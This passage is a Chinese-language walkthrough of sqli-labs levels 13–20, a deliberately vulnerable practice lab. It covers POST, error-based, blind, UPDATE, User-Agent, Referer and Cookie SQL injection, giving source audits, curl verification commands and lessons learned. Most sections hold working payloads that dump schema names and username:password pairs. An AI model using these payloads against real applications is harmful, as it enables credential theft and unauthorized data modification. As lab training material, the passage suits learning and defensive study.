和 4 关是同一套「二次包裹 + 括号」，只是搬到 POST。表单关我习惯先用 HackBar 的 Post data 批量试几种闭合，比在框里来回删改快。

---

### 第 13 关：POST，单引号 + 括号，报错注入

**1. 初见页面 & 初步判断**

登录框，`1')` 闭合。但这关成功后不显示账号密码（源码里两行 `echo` 被注释），只有一张成功图片；失败时报错照打。

**2. 源码审计**

```php
@$sql="SELECT username, password FROM users WHERE username=('$uname') and password=('$passwd') LIMIT 0,1";
//echo 'Your Login name:'. $row['username'];   // 被注释
//echo 'Your Password:' .$row['password'];
...
print_r(mysql_error());                        // 报错还在
```

**3. 漏洞核心原因**

数据回显关了、报错没关，和第 5 关一个道理，只是入口换成 POST、闭合换成 `')`。

**4. 最终 Payload & 复现步骤**

```text
uname=1') and extractvalue(1,concat(0x7e,(select database()),0x7e))#                       passwd=x
uname=1') and extractvalue(1,concat(0x7e,(select group_concat(schema_name) from information_schema.schemata),0x7e))#  passwd=x
uname=1') and updatexml(1,concat(0x7e,(select group_concat(table_name) from information_schema.tables where table_schema='security'),0x7e),1)#  passwd=x
uname=1') and updatexml(1,concat(0x7e,(select group_concat(column_name) from information_schema.columns where table_name='users' and table_schema='security'),0x7e),1)#  passwd=x
uname=1') and updatexml(1,concat(0x7e,(select group_concat(username,0x3a,password) from security.users),0x7e),1)#  passwd=x
uname=1') and (select 1 from (select count(*),concat((select database()),floor(rand(0)*2))x from information_schema.tables group by x)a)#  passwd=x
```

成功现象：`XPATH syntax error: '~security~'`、`~emails,referers,uagents,users~`、`~id,username,password~`、`~Dumb:Dumb,...~`。

![image-20261209111916969](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261209111916969.png)

**我是怎么验证的**

```bash
curl -s -X POST "http://sql/Less-13/" --data-urlencode "uname=1') and extractvalue(1,concat(0x7e,(select database()),0x7e))#" --data-urlencode "passwd=x" --data-urlencode "submit=Submit" | findstr /R /C:"XPATH syntax error[^<]*"
```

![image-20261209111935308](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261209111935308.png)

**5. 本关复盘 & 踩坑记录**

我一开始又在找 `Your Login name`，翻源码才看到那两行被注释了。以后遇到「登录成功却没内容」的关，先翻源码确认回显被删在哪，别在页面上死等。

---

### 第 14 关：POST，双引号，报错注入

**1. 初见页面 & 初步判断**

`uname=1"` 闭合，回显逻辑和 13 关一致。

**2. 源码审计**

```php
$uname='"'.$uname.'"'; $passwd='"'.$passwd.'"';
@$sql="SELECT username, password FROM users WHERE username=$uname and password=$passwd LIMIT 0,1";
// 回显两行被注释，print_r(mysql_error()) 保留
```

**3. 漏洞核心原因**

双引号包裹，报错通道可用，套路照搬 13 关。

**4. 最终 Payload & 复现步骤**

```text
uname=1" and extractvalue(1,concat(0x7e,(select database()),0x7e))#                              passwd=x
uname=1" and extractvalue(1,concat(0x7e,(select group_concat(schema_name) from information_schema.schemata),0x7e))#  passwd=x
uname=1" and updatexml(1,concat(0x7e,(select group_concat(table_name) from information_schema.tables where table_schema='security'),0x7e),1)#  passwd=x
uname=1" and updatexml(1,concat(0x7e,(select group_concat(column_name) from information_schema.columns where table_name='users' and table_schema='security'),0x7e),1)#  passwd=x
uname=1" and updatexml(1,concat(0x7e,(select group_concat(username,0x3a,password) from security.users),0x7e),1)#  passwd=x
```

![image-20261209112112316](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261209112112316.png)

**我是怎么验证的**

```bash
curl -s -X POST "http://sql/Less-14/" --data-urlencode 'uname=1" and extractvalue(1,concat(0x7e,(select database()),0x7e))#' --data-urlencode "passwd=x" --data-urlencode "submit=Submit" | findstr /R /C:"XPATH syntax error[^<]*"
```

**5. 本关复盘 & 踩坑记录**

13、14 是一对，改个引号就过。我把它们和 5、6 关放在一起记：报错注入的四关（5/6/13/14）区别只在入口（GET/POST）和闭合符。

---

### 第 15 关：POST，单引号布尔盲注

**1. 初见页面 & 初步判断**

登录框，报错被彻底注释，页面只有两张图：成功是 `flag.jpg`，失败是 `slap.jpg`。这就是判据。

**2. 源码审计**

```php
@$sql="SELECT username, password FROM users WHERE username='$uname' and password='$passwd' LIMIT 0,1";
if($row) { echo '<img src="../images/flag.jpg">'; }
else     { echo '<img src="../images/slap.jpg">'; }
//print_r(mysql_error());   // 也注释了
```

**3. 漏洞核心原因**

回显只剩图片文件名的差别，得靠响应里有没有 `flag.jpg` 来判断条件真假。

**4. 最终 Payload & 复现步骤**

```text
uname=1' or length(database())=8#      passwd=x     → flag.jpg
uname=1' or length(database())=9#      passwd=x     → slap.jpg
uname=1' or left(database(),1)='s'#   passwd=x     → flag.jpg
uname=1' or ascii(substr((select table_name from information_schema.tables where table_schema='security' limit 0,1),1,1))>100#  passwd=x
uname=1' or ascii(substr((select group_concat(username,0x3a,password) from security.users),1,1))>64#                     passwd=x
uname=admin' and if(length(database())=8,sleep(2),1)#   passwd=x   （时间盲注，约 2 秒）
```

![image-20261209121250870](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261209121250870.png)

**我是怎么验证的**

```bash
curl -s -X POST "http://sql/Less-15/" --data-urlencode "uname=1' or length(database())=8#" --data-urlencode "passwd=x" --data-urlencode "submit=Submit" | findstr /C:"flag.jpg" /C:"slap.jpg"
# flag.jpg
```

时间盲注那条我实测真条件 2.03 秒、假条件 0.01 秒。注意这里用 `or` 是因为要构造「万能登录」让页面出图，但挂 `sleep` 时得换成 `and`，否则全表每行都睡——我就这么超时过一次，20 秒才回来。

![image-20261209121821905](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261209121821905.png)

**5. 本关复盘 & 踩坑记录**

最坑的是判据藏在图片文件名里，不是文字。我一开始盯着页面找「Login name」，找了半天。以后遇到纯图片回显，直接 F12 看 HTML 里 `<img src>` 指向哪个文件。第二个坑是 `or` + `sleep` 导致全表扫描超时，前面第 9 关已经记过一次，这里又犯，得记牢。

---

### 第 16 关：POST，双引号 + 括号布尔盲注

**1. 初见页面 & 初步判断**

和 15 关一样只有 `flag.jpg` / `slap.jpg`，闭合是 `")`。

**2. 源码审计**

```php
$uname='"'.$uname.'"'; $passwd='"'.$passwd.'"';
@$sql="SELECT username, password FROM users WHERE username=($uname) and password=($passwd) LIMIT 0,1";
if($row) { /* flag.jpg */ } else { /* slap.jpg */ }
```

**3. 漏洞核心原因**

同 15 关，闭合换成 `")`。

**4. 最终 Payload & 复现步骤**

```text
uname=1") or length(database())=8#     passwd=x
uname=1") or length(database())=9#     passwd=x
uname=1") or left(database(),1)='s'#  passwd=x
uname=1") or ascii(substr((select table_name from information_schema.tables where table_schema='security' limit 0,1),1,1))>100#  passwd=x
uname=1") or ascii(substr((select group_concat(username,0x3a,password) from security.users),1,1))>64#                      passwd=x
uname=admin") and if(length(database())=8,sleep(2),1)#  passwd=x
```

**我是怎么验证的**

```bash
curl -s -X POST "http://sql/Less-16/" --data-urlencode 'uname=1") or length(database())=8#' --data-urlencode "passwd=x" --data-urlencode "submit=Submit" | findstr /C:"flag.jpg" /C:"slap.jpg"
```

时间盲注真条件 2.01 秒、假条件 0.01 秒，本机正常。

**在浏览器里怎么操作**

用户名框填 `1") or length(database())=8#`，提交后 F12 里看 `<img src>`。和 15 关的区别只是闭合串。

**5. 本关复盘 & 踩坑记录**

15、16 一对，我把「图片当布尔判据」这件事单独记进了笔记。盲注四关（8/9/15/16）判据分别是文字有無、响应耗时、图片文件名，思路一样，信道不同。

---

### 第 17 关：UPDATE 语句注入，顺手把 admin 密码改了

**1. 初见页面 & 初步判断**

这关是「修改密码」表单：`uname` + `passwd`（新密码）。我先随便填了个 `admin` / `123` 提交，页面回 `Password successfully updated` 之类的提示。翻源码才发现用户名被函数过滤了，新密码那个字段反倒没管。

**2. 源码审计**

```php
$uname=check_input($_POST['uname']);        // 被 mysql_real_escape_string + 截断 20 字符处理过
$passwd=$_POST['passwd'];                   // 漏洞行：新密码完全没过滤
@$sql="SELECT username, password FROM users WHERE username= $uname LIMIT 0,1";
$row1 = $row['username'];
$update="UPDATE users SET password = '$passwd' WHERE username='$row1'";   // 注入点在 UPDATE 里
mysql_query($update);
...
print_r(mysql_error());
```

`check_input()` 里那句 `$value = "'" . mysql_real_escape_string($value) . "'"` 把用户名包得严严实实，所以我一开始就放弃从 `uname` 下手，转去盯 `$passwd`。

**3. 漏洞核心原因**

新密码被直接拼进 `UPDATE users SET password = '$passwd'`。我传的 `'` 结束字符串后，后面整段都成了 SET 表达式的一部分，报错注入照样能把数据带出来。而且——这关最要命的——**UPDATE 是会真执行的**，注入一次就把对应用户的密码改掉了。

**4. 最终 Payload & 复现步骤**

试错：我先用了 `and` 连接，发现 `SET password = '' and ...` 里空串是假值，`and` 短路导致报错函数有时不执行，爆库能出、爆表却没反应。换成 `or` 之后稳定了。另外千万别拿 `#` 收尾，那会把 `WHERE username='...'` 一起注释掉，变成全表改密。

```text
# 用 Dumb 账号做实验（别动 admin，改完好恢复）
uname=Dumb
passwd=' or extractvalue(1,concat(0x7e,(select database()),0x7e)) or '1'='1
passwd=' or extractvalue(1,concat(0x7e,(select group_concat(schema_name) from information_schema.schemata),0x7e)) or '1'='1
passwd=' or updatexml(1,concat(0x7e,(select group_concat(table_name) from information_schema.tables where table_schema='security'),0x7e),1) or '1'='1
passwd=' or updatexml(1,concat(0x7e,(select group_concat(column_name) from information_schema.columns where table_name='users' and table_schema='security'),0x7e),1) or '1'='1
passwd=' or updatexml(1,concat(0x7e,(select group_concat(username,0x3a,password) from security.users),0x7e),1) or '1'='1
```

成功现象：`XPATH syntax error: '~security~'`、`~information_schema,aa,...~`、`~emails,referers,uagents,users~`、`~id,username,password~`。

![image-20261209123536608](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261209123536608.png)

**有一个本机没能绕过的限制**：最后一条「直接读 users 表」会报 `You can't specify target table 'users' for update in FROM clause`——MySQL 不允许 UPDATE 的子查询读同一张表。我试了套一层派生表也还是被拦，所以第 17 关我只能稳定爆到库名、表名、列名，字段值这关在本机没拿到，如实记下。真要拿全量账号密码，前面 1~4 关的联合查询早就够了。

> 关于「UPDATE 里读同表被拦」和报错注入的写法，参考了 [sqli-labs 21-30 Write Up / 0n0.fun](http://0n0.fun/post/2018/05/sqli-labs-21-30-write-up) 与 [Sqlilabs通关笔记(25-28) / bbkali](https://bbkali.github.io/2020/01/07/Sqlilabs通关笔记(25-28)绕过注入/) 里对报错函数用法的说明。

**我是怎么验证的**

```bash
curl -s -X POST "http://sql/Less-17/" --data-urlencode "uname=Dumb" --data-urlencode "passwd=' or extractvalue(1,concat(0x7e,(select database()),0x7e)) or '1'='1" --data-urlencode "submit=Submit" | findstr /R /C:"XPATH syntax error[^<]*"
```

跑完我顺手查了数据库：`SELECT id,username,password FROM users WHERE username='admin'` 里 admin 的密码已经变成了 `0`——第一次实验我用的就是 admin，被 UPDATE 写坏了。立刻用 MySQL 客户端改回 `admin`，后面 18、19 关的登录才恢复正常。

![image-20261209123614109](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261209123614109.png)

**5. 本关复盘 & 踩坑记录**

这关坑最多，我连着踩了三个：一是 `and` 短路导致报错时灵时不灵，换 `or` 才稳；二是 `#` 会把 WHERE 注释掉变成全表改密，绝对不能用；三是注入会真改数据，我第一次拿 admin 做实验，直接把后面三关的登录凭据弄坏了，排查了半天才发现是这关留下的后遗症。以后凡是 UPDATE / INSERT 型注入，一律拿一个无关紧要的测试账号下手，跑完立刻恢复。

---

### 第 18 关：User-Agent 头部注入

**1. 初见页面 & 初步判断**

登录框下面会把 `Your User Agent is: ...` 打在页面上。我先正常用 `admin / admin` 登录一次，页面回显了 UA 字符串。翻源码发现 UA 被拼进一条 INSERT，而且压根没过滤。

**2. 源码审计**

```php
$uagent = $_SERVER['HTTP_USER_AGENT'];        // 直接取请求头，没过滤
$uname = check_input($_POST['uname']);        // 用户名被转义了
$passwd = check_input($_POST['passwd']);      // 密码也被转义了
$sql="SELECT ... WHERE users.username=$uname and users.password=$passwd ...";
if($row1) {
    $insert="INSERT INTO `security`.`uagents` (`uagent`, `ip_address`, `username`) VALUES ('$uagent', '$IP', $uname)";
    mysql_query($insert);                     // 漏洞行：UA 拼进 INSERT
    print_r(mysql_error());                   // 报错回显
}
```

两个 POST 字段都被 `check_input()` 包住了，唯一的入口是 `$_SERVER['HTTP_USER_AGENT']`。而且**必须先用正确的账号密码登录成功**，才会走到 INSERT 那一步——这点我一开始没注意，拿错密码试了半天没反应。

**3. 漏洞核心原因**

INSERT 的 VALUES 里 `'$uagent'` 是字符串，我传的 `'` 提前闭合后，后面可以接任意表达式，`extractvalue` 的报错会顺着 `mysql_error()` 打回页面。请求头成了注入点。

**4. 最终 Payload & 复现步骤**

```text
User-Agent: ' and extractvalue(1,concat(0x7e,(select database()),0x7e)) and '1'='1
User-Agent: ' or extractvalue(1,concat(0x7e,(select group_concat(schema_name) from information_schema.schemata),0x7e)) or '1'='1
User-Agent: ' or updatexml(1,concat(0x7e,(select group_concat(table_name) from information_schema.tables where table_schema='security'),0x7e),1) or '1'='1
User-Agent: ' or updatexml(1,concat(0x7e,(select group_concat(column_name) from information_schema.columns where table_name='users' and table_schema='security'),0x7e),1) or '1'='1
User-Agent: ' or updatexml(1,concat(0x7e,(select group_concat(username,0x3a,password) from security.users),0x7e),1) or '1'='1
```

![image-20261209125226113](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261209125226113.png)

`and` 版和 `or` 版在这关都能出结果（INSERT 的值表达式会求值）。成功现象：`XPATH syntax error: '~security~'`、`~emails,referers,uagents,users~`、`~id,username,password~`、`~Dumb:Dumb,...~`。

**我是怎么验证的**

```cmd
curl -s -X POST "http://sql/Less-18/" -A "' or extractvalue(1,concat(0x7e,(select database()),0x7e)) or '1'='1" --data-urlencode "uname=admin" --data-urlencode "passwd=admin" --data-urlencode "submit=Submit" | findstr /R /C:"XPATH syntax error[^<]*"
```

![image-20261209125438096](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261209125438096.png)

命令写成一行是因为 Windows CMD 不认 bash 的 `\` 续行——我在自己机器上就栽过，照着网上的多行写法粘进 CMD，第一行 curl 被当完整命令执行，后面几行全成了独立命令，自然出不来结果。真想分行就用 `^` 结尾（后面不能带空格），不过一行最省事。`-A` 会把 UA 原样发过去，别让默认 UA 覆盖掉（我在脚本里踩过一次，自定义头被默认头盖了，白跑一趟）。

**在浏览器里怎么操作**

浏览器自己改 UA 不方便，我走 Burp：Proxy 拦截登录的 POST 请求，在 Repeater 里把 `User-Agent:` 那一整行换成上面那条 payload，`uname=admin&passwd=admin&submit=Submit` 保持不动，点 Go，响应里就能看到 `XPATH syntax error`。不想开 Burp 也可以装个改请求头的插件（ModHeader 之类），把 UA 设成 payload，再回页面正常登录。F12 里没法直接改 UA，只能改 Cookie / DOM，这关别指望它。

这里千万注意：**只改 UA 那一行，下面的 POST 体一个字都别动**。我一上手就在 Repeater 里手滑，把请求体敲成了 `uname=passwd=&submit=Submit`，`uname` 的值变成 `passwd=`，`passwd` 字段整个没了。结果页面回 `LOGIN ATTEMPT FAILED`，我盯着 UA 的 payload 反复换了四五遍，都以为是闭合没写对，其实压根没走到 INSERT 那一步。判断方法很简单：响应里但凡出现 `LOGIN ATTEMPT FAILED`，就是登录没过，先回头查 `uname` 和 `passwd` 两个字段，别急着改 payload。要是 `admin/admin` 怎么都登不上，再去看看第 17 关是不是把 admin 密码改坏了，我那次就是这么把凭据弄丢的。

**5. 本关复盘 & 踩坑记录**

踩了三个坑：一是忘了先登录成功，INSERT 分支根本不执行；二是在 Burp 里手滑把请求体改成了 `uname=passwd=&submit=Submit`，登录直接失败，却一直怀疑是 UA 的 payload 写错了，白折腾了好几轮；三是脚本里自定义 UA 被默认请求头覆盖，排查时还以为 payload 写错了。以后遇到「头部注入」，先确认「什么条件下才会走到那条 SQL」，再确认「我改的头到底发出去没有」，最后别忘了核对 POST 体有没有被自己改坏。做完记得把 `uagents` 表里插进来的测试记录清掉。

---

### 第 19 关：Referer 头部注入

**1. 初见页面 & 初步判断**

和 18 关几乎一样，只是回显的是 `Your Referer is: ...`。

**2. 源码审计**

```php
$uagent = $_SERVER['HTTP_REFERER'];           // 这回取的是 Referer
$insert="INSERT INTO `security`.`referers` (`referer`, `ip_address`) VALUES ('$uagent', '$IP')";
mysql_query($insert);                        // 漏洞行：两个字段的 INSERT
```

**3. 漏洞核心原因**

同 18 关，换了个请求头、换了张表，VALUES 只有两列，但注入串的写法不变。

**4. 最终 Payload & 复现步骤**

```text
Referer: ' and extractvalue(1,concat(0x7e,(select database()),0x7e)) and '1'='1
Referer: ' or extractvalue(1,concat(0x7e,(select group_concat(schema_name) from information_schema.schemata),0x7e)) or '1'='1
Referer: ' or updatexml(1,concat(0x7e,(select group_concat(table_name) from information_schema.tables where table_schema='security'),0x7e),1) or '1'='1
Referer: ' or updatexml(1,concat(0x7e,(select group_concat(column_name) from information_schema.columns where table_name='users' and table_schema='security'),0x7e),1) or '1'='1
Referer: ' or updatexml(1,concat(0x7e,(select group_concat(username,0x3a,password) from security.users),0x7e),1) or '1'='1
```

![image-20261209130232017](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261209130232017.png)

**我是怎么验证的**

```cmd
curl -s -X POST "http://sql/Less-19/" -e "' or extractvalue(1,concat(0x7e,(select database()),0x7e)) or '1'='1" --data-urlencode "uname=admin" --data-urlencode "passwd=admin" --data-urlencode "submit=Submit" | findstr /R /C:"XPATH syntax error[^<]*"
```

同样写成一行，避开 CMD 不认 `\` 续行的问题（第 18 关踩过一次）。

![image-20261209130301570](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261209130301570.png)

**在浏览器里怎么操作**

Burp Repeater 里把 `Referer:` 行换成 payload，POST 体保持 `uname=admin&passwd=admin&submit=Submit`，Go 之后看响应报错。ModHeader 这类插件也能直接设 Referer，设完回页面登录即可。

**5. 本关复盘 & 踩坑记录**

18、19 是一对，我把它们记成「POST 字段都过滤了就去找请求头」。以后审代码看到 `$_SERVER['HTTP_*']` 直接进 SQL，基本可以断定是入口。同样别忘清 `referers` 表。

---

### 第 20 关：Cookie 注入

**1. 初见页面 & 初步判断**

先用 `admin / admin` 登录，页面变成一屏信息：`YOUR COOKIE : uname = admin`、`Your Login name:admin`。F12 里能看到浏览器存了个 `uname=admin` 的 Cookie。翻源码发现，后面再访问页面时，这个 Cookie 的值被直接拼进 `SELECT`。

**2. 源码审计**

```php
// 登录成功后
setcookie('uname', $cookee, time()+3600);      // Cookie 里放的是用户名明文
...
$cookee = $_COOKIE['uname'];                  // 再访问时直接取，没过滤
$sql="SELECT * FROM users WHERE username='$cookee' LIMIT 0,1";   // 漏洞行
...
print_r(mysql_error());
```

登录那条 `SELECT` 用了 `check_input()` 包住，没洞；洞在第二次访问时读 Cookie 的地方。

**3. 漏洞核心原因**

Cookie 是客户端能随便改的，服务端却把它当成可信数据拼进 SQL。改 `uname` 的值就等于改了查询条件。

**4. 最终 Payload & 复现步骤**

```text
Cookie: uname=admin'                                  → 报错，确认闭合
Cookie: uname=-1' union select 1,2,3#               → Your Login name:2 / Your Password:3
Cookie: uname=-1' union select 1,database(),version()#
Cookie: uname=-1' union select 1,user(),@@datadir#
Cookie: uname=-1' union select 1,2,group_concat(schema_name) from information_schema.schemata#
Cookie: uname=-1' union select 1,2,group_concat(table_name) from information_schema.tables where table_schema='security'#
Cookie: uname=-1' union select 1,2,group_concat(column_name) from information_schema.columns where table_name='users' and table_schema='security'#
Cookie: uname=-1' union select 1,group_concat(username),group_concat(password) from security.users#
```

![image-20261209130616880](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261209130616880.png)

**我是怎么验证的**

```bash
curl -s -b "uname=-1%27%20union%20select%201,database(),version()%23" "http://sql/Less-20/" | findstr /C:"Your Login name:"
# Your Login name:security
```

Cookie 值里的特殊字符我做了 URL 编码，不然引号空格会让 curl 把头拆坏。

![image-20261209130641806](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261209130641806.png)

**在浏览器里怎么操作**

最方便是 F12 → Application（或「存储」）→ Cookies → `http://sql`，找到 `uname` 那行，把值改成 `-1' union select 1,2,3#`，回车后刷新页面，就能看到 `Your Login name:2`。也可以在地址栏敲 `javascript:document.cookie="uname=-1' union select 1,database(),version()#";location.reload()`（控制台里更稳）。Burp 抓包改 `Cookie:` 头同样可行，改完 Forward。

**5. 本关复盘 & 踩坑记录**

坑在「登录那一步是安全的，洞在第二次读取」。我一开始对着登录表单试了半天 `'`，一点反应没有，差点以为这关没洞。以后遇到带 Cookie 的页面，先把登录成功后的会话存下来，再单独审「读 Cookie 的那条 SQL」。另外 Cookie 值要编码，直接塞裸引号经常发不出去。

---

## 整体通关总结（基础篇）

前二十关刷下来，我把 SQL 注入的「入口 → 通道 → 武器」这三件事理顺了：

- **入口**不止 URL 参数：POST 表单、`User-Agent`、`Referer`、`Cookie` 全都能进 SQL，而且越是不起眼的地方越容易漏过滤。审代码时我现在的习惯是先全局搜 `$_GET / $_POST / $_COOKIE / $_SERVER`，再顺着变量找它进了哪条 SQL。
- **通道**决定用哪套武器：有回显位用 `union select`，没回显位但报错误用 `extractvalue / updatexml / floor+rand`，两样都没了才上布尔或时间盲注。判据可能是文字、图片文件名，或者纯粹的响应耗时。
- **闭合方式**靠试不靠背：`'`、`"`、`')`、`"`)`、`'))`，还有「变量被二次包裹」这种藏在 `$sql` 上面两行的写法。报错信息里 `near` 后面那段是白盒靶场最值钱的提示。
- **一套固定的爆库流程**：`database()/version()/user()` → `information_schema.schemata` → `tables` → `columns` → `group_concat(字段)`。这篇开头那三套模板我后面几十关一直在用，只改闭合和列数。

绕过手法这块，基础篇还只碰到「注释符」和「二次包裹」，真正开始跟过滤函数斗法是第二篇（21~37）的事。

几个环境上的实情也一并记下：第 7 关的 `into outfile` 被本机 `secure_file_priv=NULL` 挡住，没法复现，我改用布尔盲注验证了注入点；第 17 关的 UPDATE 注入会真改密码，而且 MySQL 不允许 UPDATE 子查询读同表，字段值没拿到，都按实情写了；所有改过的数据（admin、Dumb、uagents、referers）最后都恢复到了原样。

接下来打算按靶场自己的分页继续：第二篇啃过滤绕过和宽字节，第三篇看堆叠注入和 ORDER BY，第四篇是限次数的挑战关。

## 本篇参考资料

- [SQLi-Labs:Less32-Less37 / 博客园 ApricityJ](https://www.cnblogs.com/ApricityJ/p/13225520.html)（第 7 关 `into outfile` 标准写法的描述）
- [SQL注入详解 32-37关 / CSDN](https://blog.csdn.net/weixin_45744814/article/details/120657452)（同上）
- [sqli-labs 21-30 Write Up / 0n0.fun](http://0n0.fun/post/2018/05/sqli-labs-21-30-write-up)（报错注入与 UPDATE 场景的函数用法）
- [Sqlilabs通关笔记(25-28)绕过注入 / bbkali](https://bbkali.github.io/2020/01/07/Sqlilabs通关笔记(25-28)绕过注入/)（空格与注释被过滤时的替代写法）

